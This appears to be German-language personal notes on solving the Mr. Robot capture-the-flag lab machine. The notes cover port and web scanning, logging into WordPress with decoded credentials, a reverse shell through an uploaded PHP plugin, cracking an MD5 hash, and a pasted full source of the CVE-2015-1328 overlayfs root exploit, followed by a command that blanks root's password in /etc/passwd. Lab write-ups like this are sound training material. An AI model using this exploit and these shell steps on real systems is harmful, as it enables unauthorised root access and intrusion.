### Mr. Robot Virtual Machine

## Nach ip Geräten im netz suchen
`netdiscover -r 10.10.1.0/24` 

Mr. Robot -> 10.10.1.3

## Ports scannen

`nmap 10.10.1.3` 
  
Sollten Http(80) und Https(443) ports offen sein

Urls checken

`nmap 10.10.1.3 --script=http-enum`

Ergebnis: 

```Starting Nmap 7.92 ( https://nmap.org ) at 2022-05-04 04:05 EDT
Nmap scan report for 10.10.1.3
Host is up (0.00084s latency).
Not shown: 997 filtered tcp ports (no-response)
PORT    STATE  SERVICE
22/tcp  closed ssh
80/tcp  open   http
| http-enum: 
|   /admin/: Possible admin folder
|   /admin/index.html: Possible admin folder
|   /wp-login.php: Possible admin folder
|   /robots.txt: Robots file
|   /feed/: Wordpress version: 4.3.1
|   /wp-includes/images/rss.png: Wordpress version 2.2 found.
|   /wp-includes/js/jquery/suggest.js: Wordpress version 2.5 found.
|   /wp-includes/images/blank.gif: Wordpress version 2.6 found.
|   /wp-includes/js/comment-reply.js: Wordpress version 2.7 found.
|   /wp-login.php: Wordpress login page.
|   /wp-admin/upgrade.php: Wordpress login page.
|   /readme.html: Interesting, a readme.
|   /0/: Potentially interesting folder
|_  /image/: Potentially interesting folder
443/tcp open   https
| http-enum: 
|   /admin/: Possible admin folder
|   /admin/index.html: Possible admin folder
|   /wp-login.php: Possible admin folder
|   /robots.txt: Robots file
|   /feed/: Wordpress version: 4.3.1
|   /wp-includes/images/rss.png: Wordpress version 2.2 found.
|   /wp-includes/js/jquery/suggest.js: Wordpress version 2.5 found.
|   /wp-includes/images/blank.gif: Wordpress version 2.6 found.
|   /wp-includes/js/comment-reply.js: Wordpress version 2.7 found.
|   /wp-login.php: Wordpress login page.
|   /wp-admin/upgrade.php: Wordpress login page.
|   /readme.html: Interesting, a readme.
|   /0/: Potentially interesting folder
|_  /image/: Potentially interesting folder
MAC Address: 08:00:27:49:F1:15 (Oracle VirtualBox virtual NIC)

Nmap done: 1 IP address (1 host up) scanned in 98.58 seconds
```

## Interssanten seiten

* 10.10.1.3/robots.txt
> User-agent: *\
> fsocity.dic\
> key-1-of-3.txt

* 10.10.1.3/wp-login.php
> Anmelde seite

* 10.10.1.3/key-1-of-3.txt
> 073403c8a58a1f80d943455fb30724b9\
> Via `wget http://10.10.1.3/key-1-of-3.txt` Gefundenen key speichern/herrunterladen

* 10.10.1.3/fsocity.dic
> Lädt File mit Vielen Wörtern Herunter für z.b. eine Brute Force Attacke

## Weiter Suchen

Befehl
`nikto -host  10.10.1.3`

```
- Nikto v2.1.6
---------------------------------------------------------------------------
+ Target IP:          10.10.1.3
+ Target Hostname:    10.10.1.3
+ Target Port:        80
+ Start Time:         2022-05-05 04:08:36 (GMT-4)
---------------------------------------------------------------------------
+ Server: Apache
+ The X-XSS-Protection header is not defined. This header can hint to the user agent to protect against some forms of XSS
+ The X-Content-Type-Options header is not set. This could allow the user agent to render the content of the site in a different fashion to the MIME type
+ Retrieved x-powered-by header: PHP/5.5.29
+ No CGI Directories found (use '-C all' to force check all possible dirs)
+ Uncommon header 'tcn' found, with contents: list
+ Apache mod_negotiation is enabled with MultiViews, which allows attackers to easily brute force file names. See http://www.wisec.it/sectou.php?id=4698ebdc59d15. The following alternatives for 'index' were found: index.html, index.php
+ OSVDB-3092: /admin/: This might be interesting...
+ OSVDB-3092: /readme: This might be interesting...
+ Uncommon header 'link' found, with contents: <http://10.10.1.3/?p=23>; rel=shortlink
+ /wp-links-opml.php: This WordPress script reveals the installed version.
+ OSVDB-3092: /license.txt: License file found may identify site software.
+ /admin/index.html: Admin login page/section found.
+ Cookie wordpress_test_cookie created without the httponly flag
+ /wp-login/: Admin login page/section found.
+ /wordpress: A Wordpress installation was found.
+ /wp-admin/wp-login.php: Wordpress login found
+ /wordpresswp-admin/wp-login.php: Wordpress login found
+ /blog/wp-login.php: Wordpress login found
+ /wp-login.php: Wordpress login found
+ /wordpresswp-login.php: Wordpress login found
+ 7889 requests: 0 error(s) and 19 item(s) reported on remote host
+ End Time:           2022-05-05 04:11:30 (GMT-4) (174 seconds)
---------------------------------------------------------------------------
+ 1 host(s) tested
```

* 10.10.1.3/license.txt
> sus\
> Am ende ZWxsaW90OkVSMjgtMDY1Mgo= \
> Padding verrät Base64 Codierung \

`echo ZWxsaW90OkVSMjgtMDY1Mgo= | base64 -d`

> elliot:ER28-0652
Username passwort?

Anmelde test ergibt das man sich anmelden kann

## In Wordpress

Zweiter User, ohne mehr rechte

remote Shell implementation?

costom php plugin mit remote shell uploaden

 `nc -v -n -l -p 1234`
für bessere Shell
`uname -a; w; id; /bin/bash -i
`

https://pentestmonkey.net/tools/web-shells/php-reverse-shell

https://github.com/pentestmonkey/php-reverse-shell/blob/master/php-reverse-shell.php

https://stackoverflow.com/questions/48940362/how-to-upload-totally-custom-php-web-files-into-wordpress

https://github.com/lukechilds/reverse-shell

shell_exec('ls -lart');

## in der Shell

in /home/robot/key-2-of-3.txt
>der 2te key aber ohne zugriff

in /home/robot/password.raw-md5

md5 hash gefunden
> robot:c3fcd3d76192e4007dfb496cca67e13b \
> löst sich auf zu abcdefghijklmnopqrstuvwxyz
https://md5hashing.netabcdefghijklmnopqrstuvwxyz/hash/md5/c3fcd3d76192e4007dfb496cca67e13b

su BENUTZERNAME

https://www.exploit-db.com/exploits/44299
https://www.youtube.com/watch?v=jHJd-5NvWlQ&ab_channel=VitalyNikolenko
https://github.com/mzet-/linux-exploit-suggester

dirty pipe exploit?
https://dirtypipe.cm4all.com/
https://haxx.in/files/dirtypipez.c


https://www.exploit-db.com/exploits/37292

```
printf "%s\n" $'
/*
# Exploit Title: ofs.c - overlayfs local root in ubuntu
# Date: 2015-06-15
# Exploit Author: rebel
# Version: Ubuntu 12.04, 14.04, 14.10, 15.04 (Kernels before 2015-06-15)
# Tested on: Ubuntu 12.04, 14.04, 14.10, 15.04
# CVE : CVE-2015-1328     (http://people.canonical.com/~ubuntu-security/cve/2015/CVE-2015-1328.html)

*=*=*=*=*=*=*=*=*=*=*=*=*=*=*=*=*=*=*=*=*=*=*=*=*=*=*=*=*=*=*
CVE-2015-1328 / ofs.c
overlayfs incorrect permission handling + FS_USERNS_MOUNT

user@ubuntu-server-1504:~$ uname -a
Linux ubuntu-server-1504 3.19.0-18-generic #18-Ubuntu SMP Tue May 19 18:31:35 UTC 2015 x86_64 x86_64 x86_64 GNU/Linux
user@ubuntu-server-1504:~$ gcc ofs.c -o ofs
user@ubuntu-server-1504:~$ id
uid=1000(user) gid=1000(user) groups=1000(user),24(cdrom),30(dip),46(plugdev)
user@ubuntu-server-1504:~$ ./ofs
spawning threads
mount #1
mount #2
child threads done
/etc/ld.so.preload created
creating shared library
# id
uid=0(root) gid=0(root) groups=0(root),24(cdrom),30(dip),46(plugdev),1000(user)

greets to beist & kaliman
2015-05-24
%rebel%
*=*=*=*=*=*=*=*=*=*=*=*=*=*=*=*=*=*=*=*=*=*=*=*=*=*=*=*=*=*=*
*/

#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sched.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/mount.h>
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sched.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/mount.h>
#include <sys/types.h>
#include <signal.h>
#include <fcntl.h>
#include <string.h>
#include <linux/sched.h>

#define LIB "#include <unistd.h>\\n\\nuid_t(*_real_getuid) (void);\\nchar path[128];\\n\\nuid_t\\ngetuid(void)\\n{\\n_real_getuid = (uid_t(*)(void)) dlsym((void *) -1, \\"getuid\\");\\nreadlink(\\"/proc/self/exe\\", (char *) &path, 128);\\nif(geteuid() == 0 && !strcmp(path, \\"/bin/su\\")) {\\nunlink(\\"/etc/ld.so.preload\\");unlink(\\"/tmp/ofs-lib.so\\");\\nsetresuid(0, 0, 0);\\nsetresgid(0, 0, 0);\\nexecle(\\"/bin/sh\\", \\"sh\\", \\"-i\\", NULL, NULL);\\n}\\n    return _real_getuid();\\n}\\n"

static char child_stack[1024*1024];

static int
child_exec(void *stuff)
{
    char *file;
    system("rm -rf /tmp/ns_sploit");
    mkdir("/tmp/ns_sploit", 0777);
    mkdir("/tmp/ns_sploit/work", 0777);
    mkdir("/tmp/ns_sploit/upper",0777);
    mkdir("/tmp/ns_sploit/o",0777);

    fprintf(stderr,"mount #1\\n");
    if (mount("overlay", "/tmp/ns_sploit/o", "overlayfs", MS_MGC_VAL, "lowerdir=/proc/sys/kernel,upperdir=/tmp/ns_sploit/upper") != 0) {
// workdir= and "overlay" is needed on newer kernels, also can\'t use /proc as lower
        if (mount("overlay", "/tmp/ns_sploit/o", "overlay", MS_MGC_VAL, "lowerdir=/sys/kernel/security/apparmor,upperdir=/tmp/ns_sploit/upper,workdir=/tmp/ns_sploit/work") != 0) {
            fprintf(stderr, "no FS_USERNS_MOUNT for overlayfs on this kernel\\n");
            exit(-1);
        }
        file = ".access";
        chmod("/tmp/ns_sploit/work/work",0777);
    } else file = "ns_last_pid";

    chdir("/tmp/ns_sploit/o");
    rename(file,"ld.so.preload");

    chdir("/");
    umount("/tmp/ns_sploit/o");
    fprintf(stderr,"mount #2\\n");
    if (mount("overlay", "/tmp/ns_sploit/o", "overlayfs", MS_MGC_VAL, "lowerdir=/tmp/ns_sploit/upper,upperdir=/etc") != 0) {
        if (mount("overlay", "/tmp/ns_sploit/o", "overlay", MS_MGC_VAL, "lowerdir=/tmp/ns_sploit/upper,upperdir=/etc,workdir=/tmp/ns_sploit/work") != 0) {
            exit(-1);
        }
        chmod("/tmp/ns_sploit/work/work",0777);
    }

    chmod("/tmp/ns_sploit/o/ld.so.preload",0777);
    umount("/tmp/ns_sploit/o");
}

int
main(int argc, char **argv)
{
    int status, fd, lib;
    pid_t wrapper, init;
    int clone_flags = CLONE_NEWNS | SIGCHLD;

    fprintf(stderr,"spawning threads\\n");

    if((wrapper = fork()) == 0) {
        if(unshare(CLONE_NEWUSER) != 0)
            fprintf(stderr, "failed to create new user namespace\\n");

        if((init = fork()) == 0) {
            pid_t pid =
                clone(child_exec, child_stack + (1024*1024), clone_flags, NULL);
            if(pid < 0) {
                fprintf(stderr, "failed to create new mount namespace\\n");
                exit(-1);
            }

            waitpid(pid, &status, 0);

        }

        waitpid(init, &status, 0);
        return 0;
    }

    usleep(300000);

    wait(NULL);

    fprintf(stderr,"child threads done\\n");

    fd = open("/etc/ld.so.preload",O_WRONLY);

    if(fd == -1) {
        fprintf(stderr,"exploit failed\\n");
        exit(-1);
    }

    fprintf(stderr,"/etc/ld.so.preload created\\n");
    fprintf(stderr,"creating shared library\\n");
    lib = open("/tmp/ofs-lib.c",O_CREAT|O_WRONLY,0777);
    write(lib,LIB,strlen(LIB));
    close(lib);
    lib = system("gcc -fPIC -shared -o /tmp/ofs-lib.so /tmp/ofs-lib.c -ldl -w");
    if(lib != 0) {
        fprintf(stderr,"couldn\'t create dynamic library\\n");
        exit(-1);
    }
    write(fd,"/tmp/ofs-lib.so\\n",16);
    close(fd);
    system("rm -rf /tmp/ns_sploit /tmp/ofs-lib.c");
    execl("/bin/su","su",NULL);
}' > dp.c
```

gcc dp.c -o dc

ytt sehll bekommen
`python3 -c 'import pty; pty.spawn("/bin/bash");'`

`su robot`

in /home/robot/key-2-of-3.txt
>der 2te key jetzt mit zugriff\
>key: 822c73956184f694993bede3eb39f959

echo -e "abcdefghijklmnopqrstuvwxyz" | sudo -S -u robot -n dc   

echo abcdefghijklmnopqrstuvwxyz | sudo -S -u robot -n dc

echo abcdefghijklmnopqrstuvwxyz | sudo -S dc robot

/opt/bitnami/apps/wordpress/htdocs/wp-content/plugins/shell/test.php

root:x:0:0:root:/root:/bin/bash

root::0:0:root:/root:/bin/bash

sed -i 's/root:x:0:0:root:/root:/bin/bash/root::0:0:root:/root:/bin/bash/g' /etc/passwd

